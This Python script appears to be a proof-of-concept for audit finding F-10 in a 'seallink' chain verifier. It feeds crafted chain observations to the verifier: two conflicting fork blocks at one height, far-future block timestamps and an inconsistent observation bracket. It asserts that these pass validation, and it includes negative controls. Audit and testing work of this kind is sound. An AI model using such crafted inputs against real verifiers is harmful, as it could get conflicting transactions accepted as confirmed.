#!/usr/bin/env python3
"""PoC for F-10 [HIGH, Class I — H2-04 #1 & #2]:
ChainView Equivocating Fork Blocks / Non-Monotonic Block Times & Provisional Auth Clock Bypasses:
  (1) tools/seallink_verifier.py:2754-2756 (check_chain_observation) never checks height
      uniqueness in blocks[] or block_times monotonicity/future bounds: a single ChainView
      with blocks = {H_A: 100, H_B: 100, H_tip: 150} AND non-monotonic / far-future
      block_times PASSES check_chain_observation() cleanly (None), allowing txs from BOTH
      conflicting forks at h=100 to verify simultaneously as confirmed at height 100!
  (2) tools/seallink_verifier.py:4883-4898 (_check_provisional_auth_clock) accepts a
      rebracket_tip with far-future header_time (header_time - now > S=7200) AND an
      inconsistent observation_bracket (consistent=False), violating SPEC-02 §2.2:66!

Runs strictly offline with strict Draft 2020-12 JSON Schema validation enabled.
"""
from __future__ import annotations

import pathlib
import sys
import time

ROOT = pathlib.Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def make_base_cv(tip_h: int, now: int) -> dict:
    bh_a = h32("f10-h100-fork-A")
    bh_b = h32("f10-h100-fork-B")
    bh_tip = h32("f10-tip")
    return {
        "network": "main",
        "genesis": sv.Tier1Verifier().pinned_genesis,
        "tip_height": tip_h,
        "tip_hash": bh_tip,
        "tip_header_time": now - 60,
        "now": now,
        "clock_watermark": now - 10,
        "tip_first_sight": now - 30,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "best_header_height": tip_h,
        "comparison_peers": [{"healthy": True, "height": tip_h, "hash_at_tip": bh_tip}],
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": bh_tip},
            "end": {"height": tip_h, "hash": bh_tip},
        },
        "blocks": {bh_a: 100, bh_b: 100, bh_tip: tip_h},
        "block_times": {
            bh_a: now + 999_999,  # far future!
            bh_b: now - 999_999,  # non-monotonic conflicting fork!
            bh_tip: now - 60,
        },
        "txs": {
            h32("tx-fork-a"): {"confirmed_height": 100, "block_hash": bh_a, "inputs": [], "outputs": {}},
            h32("tx-fork-b"): {"confirmed_height": 100, "block_hash": bh_b, "inputs": [], "outputs": {}},
        },
        "utxos": {},
        "spent_by": {},
        "names": {},
    }


def main() -> None:
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)
    assert v.enforce_schemas is True and v.require_jsonschema is True

    now = int(time.time())
    tip_h = 150

    # --- EXPLOIT (1): Fork-equivocating blocks[] + far-future non-monotonic block_times PASS check_chain_observation ---
    cv_fork = sv.ChainView(make_base_cv(tip_h, now))
    assert v.check_chain_observation(cv_fork, risk_class=1) is None
    # Both conflicting fork transactions verify as confirmed at height 100 simultaneously!
    assert v._tx_confirmed_height(cv_fork.get_tx(h32("tx-fork-a")), cv_fork) == 100
    assert v._tx_confirmed_height(cv_fork.get_tx(h32("tx-fork-b")), cv_fork) == 100

    # Negative control for (1): Mismatched tip_hash height in blocks[] IS caught (CHAIN_OBSERVATION_VOID)
    cv_bad_tip = make_base_cv(tip_h, now)
    cv_bad_tip["blocks"][cv_bad_tip["tip_hash"]] = tip_h - 1
    assert v.check_chain_observation(sv.ChainView(cv_bad_tip), risk_class=1) == "CHAIN_OBSERVATION_VOID"

    # --- EXPLOIT (2): _check_provisional_auth_clock omits rebracket_tip future header_time & bracket consistency ---
    cv_rb_raw = make_base_cv(tip_h, now)
    cv_rb_raw["observation_bracket"]["consistent"] = False
    cv_rb_raw["rebracket_tip"] = {
        "height": tip_h + 5,
        "hash": h32("f10-other-tip"),
        "now": now + 10,
        "clock_watermark": now,
        "header_time": now + 100_000,  # exceeds S=7200 by >13x!
    }
    assert v._check_provisional_auth_clock(sv.ChainView(cv_rb_raw)) is None

    # Negative control for (2): Clock regression on rebracket_tip (rb_now < now) IS caught (CHAIN_CLOCK_ERROR)
    cv_rb_neg = make_base_cv(tip_h, now)
    cv_rb_neg["rebracket_tip"] = {"now": now - 5, "clock_watermark": now - 10}
    assert v._check_provisional_auth_clock(sv.ChainView(cv_rb_neg)) == "CHAIN_CLOCK_ERROR"

    print(
        "PASS F-10: Confirmed check_chain_observation accepts conflicting fork blocks={H_A:100, H_B:100} "
        "& far-future block_times AND _check_provisional_auth_clock skips rebracket_tip header_time & bracket checks "
        "+ negative controls."
    )


if __name__ == "__main__":
    main()
